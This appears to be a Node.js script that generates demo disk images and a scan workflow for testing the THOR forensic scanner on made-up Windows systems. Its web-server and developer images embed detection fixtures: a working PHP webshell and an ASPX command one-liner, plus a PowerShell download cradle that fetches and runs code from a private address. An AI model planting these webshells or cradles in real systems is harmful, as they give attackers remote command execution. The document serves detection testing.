// Demo disk images for trying workflows by hand (macOS, hdiutil): five small raw FAT images (.dd) of made-up Windows systems, most of them
// clean and two with files THOR reports, one damaged image that cannot be mounted, a file that is not an image, and a workflow to import
// that mounts each image read-only, scans it, publishes the report and detaches it again.
//
//   node scripts/make-demo-images.mjs [folder]      (default: demo/disk-image-folders/ in the repository, which git ignores)
//
// Nothing here is malware: the "suspicious" files are a few lines of text (a two-line PHP webshell, an ASPX one-liner, a PowerShell download
// cradle that points at a private address, and a text file named mimikatz.exe). THOR reports them by their names and patterns. They are
// generated rather than kept in git, so that no scanner on a checkout ever quarantines the repository.
import { execFileSync } from 'node:child_process'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { fileURLToPath } from 'node:url'

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
const out = path.resolve(process.argv[2] ?? path.join(root, 'demo', 'disk-image-folders'))

if (process.platform !== 'darwin') {
  console.error('This script builds the images with hdiutil, which exists only on macOS.')
  process.exit(1)
}

const hosts = `# Copyright (c) 1993-2009 Microsoft Corp.
#
# This is a sample HOSTS file used by Microsoft TCP/IP for Windows.
#
# localhost name resolution is handled within DNS itself.
#	127.0.0.1       localhost
#	::1             localhost
`
const windows = {
  'Windows/System32/drivers/etc/hosts': hosts,
  'Windows/System32/drivers/etc/services': 'echo                7/tcp\r\nftp                21/tcp\r\nssh                22/tcp\r\nhttp               80/tcp    www\r\n',
  'Windows/Logs/CBS/CBS.log': '2026-10-28 08:14:02, Info  CBS    Session: 31146843_1023417 initialized by client WindowsUpdateAgent.\r\n2026-10-28 08:14:09, Info  CBS    Exec: Processing complete.\r\n',
  'Windows/Temp/MpSigStub.log': 'Signature update started 2026-10-29 06:00:11\r\nSignature update finished, result 0x0\r\n',
  'ProgramData/Microsoft/Windows/Start Menu/Programs/StartUp/desktop.ini': '[.ShellClassInfo]\r\nLocalizedResourceName=@%SystemRoot%\\system32\\shell32.dll,-21787\r\n'
}
const user = (name, files) => Object.fromEntries(Object.entries(files).map(([p, c]) => [`Users/${name}/${p}`, c]))

const images = [
  {
    name: 'WKS-ACCT-01',
    about: 'Accounting workstation. Clean.',
    files: {
      ...windows,
      ...user('jbauer', {
        'Documents/Budget 2027 draft.csv': 'Cost centre;Q1;Q2;Q3;Q4\r\nFacilities;41200;39800;40100;43900\r\nIT;88400;91000;86500;99200\r\n',
        'Documents/Invoices/INV-2026-1043.txt': 'Invoice INV-2026-1043\r\nCustomer: Northwind Traders\r\nAmount due: 12,480.00 EUR\r\nDue: 2026-11-30\r\n',
        'Documents/Invoices/INV-2026-1044.txt': 'Invoice INV-2026-1044\r\nCustomer: Contoso Ltd\r\nAmount due: 3,210.50 EUR\r\nDue: 2026-12-05\r\n',
        'Desktop/todo.txt': '- reconcile October statements\r\n- send budget draft to M. Keller\r\n',
        'AppData/Local/Temp/excel-autosave.log': 'Autosave 2026-10-30 16:02 Budget 2027 draft.xlsx\r\n'
      })
    }
  },
  {
    name: 'WKS-HR-02',
    about: 'HR workstation. Clean.',
    files: {
      ...windows,
      ...user('skrause', {
        'Documents/Onboarding checklist.txt': 'Day 1: badge, laptop, accounts\r\nDay 2: safety briefing\r\nWeek 1: meet the team\r\n',
        'Documents/Holiday calendar 2027.csv': 'Date;Holiday\r\n2027-01-01;New Year\r\n2027-05-01;Labour Day\r\n2027-12-25;Christmas\r\n',
        'Desktop/meeting notes.txt': 'Interview panel Thursday 10:00, room 2.14\r\n',
        'Downloads/benefits-overview.txt': 'Pension, health insurance, public transport ticket.\r\n'
      })
    }
  },
  {
    name: 'SRV-WEB-01',
    about: 'Web server. Two webshells in the upload folder and a web server log line that calls one: THOR reports three Warnings.',
    files: {
      ...windows,
      'inetpub/wwwroot/index.html': '<!doctype html>\n<html><head><title>Contoso intranet</title><link rel="stylesheet" href="css/site.css"></head>\n<body><h1>Welcome</h1><p>Canteen menu and phone list.</p><script src="js/app.js"></script></body></html>\n',
      'inetpub/wwwroot/css/site.css': 'body { font-family: sans-serif; margin: 2rem; }\nh1 { color: #234; }\n',
      'inetpub/wwwroot/js/app.js': "document.addEventListener('DOMContentLoaded', () => console.log('ready'))\n",
      'inetpub/wwwroot/web.config': '<?xml version="1.0" encoding="UTF-8"?>\n<configuration><system.webServer><defaultDocument><files><add value="index.html" /></files></defaultDocument></system.webServer></configuration>\n',
      'inetpub/wwwroot/uploads/cmd.php': `<?php\nif(isset($_REQUEST['cmd'])){\n        echo "<pre>";\n        $cmd = ($_REQUEST['cmd']);\n        system($cmd);\n        echo "</pre>";\n        die;\n}\n?>\n`,
      'inetpub/wwwroot/uploads/shell.aspx': '<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe", "/c " + Request["c"]); %>\n',
      'inetpub/logs/LogFiles/W3SVC1/u_ex261030.log': '#Fields: date time s-ip cs-method cs-uri-stem sc-status\n2026-10-30 09:12:44 10.0.0.20 GET /index.html 200\n2026-10-30 22:41:03 10.0.0.20 POST /uploads/cmd.php 200\n'
    }
  },
  {
    name: 'WKS-DEV-03',
    about: 'Developer workstation. A hack tool name in the public downloads and a download cradle in AppData: THOR reports an Alert and a Warning.',
    files: {
      ...windows,
      ...user('mweber', {
        'Documents/projects/inventory/README.md': '# Inventory service\n\nRun `npm start`.\n',
        'Documents/projects/inventory/src/index.js': "const http = require('http')\nhttp.createServer((q, r) => r.end('ok')).listen(8080)\n",
        'Desktop/standup.txt': 'Fix pagination bug, review PR 412.\r\n',
        'AppData/Roaming/update.ps1': "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwAC4AMAAuADAALgA1AC8AYQAnACkA\r\nIEX (New-Object Net.WebClient).DownloadString('http://10.0.0.5/a')\r\n"
      }),
      'Users/Public/Downloads/mimikatz.exe': 'Not a program: a text file with the name of a well-known credential dumping tool, for testing.\r\n'
    }
  },
  {
    name: 'LAPTOP-SALES-04',
    about: 'Sales laptop. Clean.',
    files: {
      ...windows,
      ...user('lneumann', {
        'Documents/Customers/Northwind visit report.txt': 'Visited Northwind on 2026-10-21. Interested in the premium plan.\r\n',
        'Documents/Customers/Fabrikam offer.txt': 'Offer 2026-118, valid until 2026-12-31.\r\n',
        'Desktop/travel expenses October.csv': 'Date;Item;Amount\r\n2026-10-21;Train;84.40\r\n2026-10-21;Hotel;129.00\r\n',
        'Downloads/price-list-2027.txt': 'Basic 19 EUR, Premium 49 EUR, Enterprise on request.\r\n'
      })
    }
  }
]

fs.mkdirSync(out, { recursive: true })
const work = fs.mkdtempSync(path.join(os.tmpdir(), 'thor-ui-demo-images-'))
try {
  for (const img of images) {
    const src = path.join(work, img.name)
    for (const [rel, content] of Object.entries(img.files)) {
      const p = path.join(src, rel)
      fs.mkdirSync(path.dirname(p), { recursive: true })
      fs.writeFileSync(p, content)
    }
    const dest = path.join(out, `${img.name}.dd`)
    fs.rmSync(dest, { force: true })
    // A raw image of a FAT16 file system without a partition table, as a dd of a small volume would be.
    execFileSync('hdiutil', ['create', '-quiet', '-srcfolder', src, '-fs', 'MS-DOS FAT16', '-format', 'UDTO', '-layout', 'NONE', '-volname', img.name.slice(0, 11), path.join(work, img.name)])
    fs.renameSync(path.join(work, `${img.name}.cdr`), dest)
    console.log(`  ${img.name}.dd  ${img.about}`)
  }
  // An image whose first sectors are gone: no file system is recognised, so mounting it fails.
  const damaged = Buffer.alloc(2 * 1024 * 1024)
  for (let i = 0; i < damaged.length; i++) damaged[i] = (i * 2654435761) >>> 24
  fs.writeFileSync(path.join(out, 'WKS-OLD-05.dd'), damaged)
  console.log('  WKS-OLD-05.dd  Damaged: it cannot be mounted (to see a failing preparation step).')
  fs.writeFileSync(path.join(out, 'case-notes.txt'), 'Case 2026-117: images received 2026-10-31 from the client. Not an image: a Find files step for *.dd leaves it out.\n')
} finally {
  fs.rmSync(work, { recursive: true, force: true })
}

// A workflow to import (Workflows → Import): Find files, then for each image mount, scan, publish, and detach in cleanup.
const id = (n) => `demo${n}`
const workflow = {
  format: 'thor-ui-workflow',
  schema: 1,
  id: 'demoimages',
  name: 'Demo: process disk images',
  description: 'Mounts each .dd image read-only with hdiutil, scans it with THOR, publishes the HTML report and detaches the image again (macOS).',
  parameters: [
    { name: 'imageFolder', label: 'Folder with the images', type: 'path', required: true, default: out },
    { name: 'reportFolder', label: 'Folder for the reports', type: 'path', required: true, default: path.join(out, 'published-reports') }
  ],
  steps: [
    { id: id(1), key: 'images', kind: 'find-files', title: 'Find the images', config: { directory: '{{ params.imageFolder }}', include: ['*.dd'], exclude: [], recursive: false, hidden: false, limit: 100 }, retry: { count: 0, delaySec: 10 }, onFailure: 'stop' },
    {
      kind: 'for-each',
      id: id(2),
      key: 'image',
      title: 'For each image',
      collection: '{{ steps.images.files }}',
      labelField: 'name',
      maxActive: 1,
      maxItems: 100,
      confirmItems: true,
      steps: [
        {
          id: id(3),
          key: 'mount',
          kind: 'command',
          title: 'Mount the image read-only',
          config: {
            shell: 'bash',
            script: [
              '# Attach the raw image read-only, without showing it in the Finder, at a folder in the item\'s work folder.',
              'M="$THOR_UI_WORK_DIR/mnt"',
              'mkdir -p "$M"',
              'hdiutil attach -readonly -nobrowse -noautoopen -imagekey diskimage-class=CRawDiskImage -mountpoint "$M" "$IMAGE" || { rmdir "$M"; exit 1; }',
              'echo "dir=$M" >> "$THOR_UI_OUTPUT"'
            ].join('\n'),
            inputs: [{ name: 'IMAGE', value: '{{ item.path }}' }],
            outputs: [{ name: 'dir', kind: 'path', required: true }],
            timeoutMin: 5,
            checks: { exitCodes: [0] }
          },
          retry: { count: 1, delaySec: 5 },
          onFailure: 'skip-item'
        },
        { id: id(4), key: 'scan', kind: 'thor-scan', title: 'Scan the image', config: { scan: { host: '{{ item.stem }}', roots: ['{{ steps.mount.dir }}'], mappings: [], targetOs: 'Windows', threads: '', sizeLimit: '', excludes: '', audit: null }, incompleteCoverage: 'warn' }, retry: { count: 0, delaySec: 10 }, onFailure: 'skip-item' },
        { id: id(5), key: 'publish', kind: 'publish-reports', title: 'Publish the report', config: { scanStep: 'scan', reports: ['html'], destination: '{{ params.reportFolder }}', fileName: '{{ scan.hostname }}_{{ scan.date }}_{{ scan.id }}_{{ file.name }}', onCollision: 'fail' }, retry: { count: 1, delaySec: 10 }, onFailure: 'skip-item' }
      ],
      cleanup: [
        {
          id: id(6),
          key: 'detach',
          kind: 'command',
          title: 'Detach the image',
          config: {
            shell: 'bash',
            script: [
              'M="$THOR_UI_WORK_DIR/mnt"',
              '[ -d "$M" ] || exit 0',
              '# Only when something is mounted there (a mount point is on another device than its folder): a failed mount left nothing to detach.',
              'if [ "$(stat -f %d "$M")" != "$(stat -f %d "$M/..")" ]; then hdiutil detach "$M"; fi',
              'rmdir "$M"'
            ].join('\n'),
            inputs: [],
            outputs: [],
            timeoutMin: 5,
            checks: { exitCodes: [0] }
          },
          retry: { count: 2, delaySec: 5 },
          onFailure: 'stop',
          when: ['success', 'failure', 'cancelled'],
          undoes: ['mount']
        }
      ]
    }
  ],
  cleanup: [],
  createdAt: new Date().toISOString(),
  updatedAt: new Date().toISOString()
}
fs.writeFileSync(path.join(out, 'process-demo-images.thor-workflow.json'), JSON.stringify(workflow, null, 2) + '\n')

fs.writeFileSync(
  path.join(out, 'README.md'),
  `# Demo disk images for workflows

Made by \`node scripts/make-demo-images.mjs\` (macOS). Raw images (.dd) of small FAT file systems with the folders of made-up Windows systems.
Nothing in them is malware: the files THOR reports are a few lines of text that look like attack tools.

| Image | What is in it | What THOR reports |
| --- | --- | --- |
${images.map((i) => `| ${i.name}.dd | ${i.about.split('.')[0]}. | ${i.about.includes('THOR reports') ? i.about.split('THOR reports ')[1].replace(/\.$/, '') : 'nothing'} |`).join('\n')}
| WKS-OLD-05.dd | Damaged: no file system is recognised | it cannot be mounted, so it is not scanned |
| case-notes.txt | Not an image | left out by a Find files step for *.dd |

## Try it

1. In THOR UI, open **Workflows**, choose **Import** and pick \`process-demo-images.thor-workflow.json\` in this folder.
2. **Review and start** it: THOR UI first shows the two commands it runs (mount and detach) and where it publishes; **Mark as reviewed and
   start**. The folders are filled in; reports go to \`published-reports/\` here.
3. Choose the images to process. WKS-OLD-05 fails to mount and is skipped; its cleanup has nothing to detach.

Things to try: set *Items at the same time* to 2; change *Mount the image read-only* to *Wait for me* when it fails; set the file name of
*Publish the report* to \`{{ scan.hostname }}.html\` and run it twice (the second publication fails, because nothing is overwritten, and a
retry after moving the file publishes without another scan); press Pause or Stop during a scan. More in docs/workflows.md of THOR UI.

Mounting uses \`hdiutil attach -readonly -nobrowse\`. On recent macOS it prints that the command is deprecated; it still works, and output
on stderr does not fail a step. If an image stays mounted after an experiment: \`hdiutil info\`, then \`hdiutil detach <mount point>\`.
`
)
console.log(`\nDone: ${out}`)
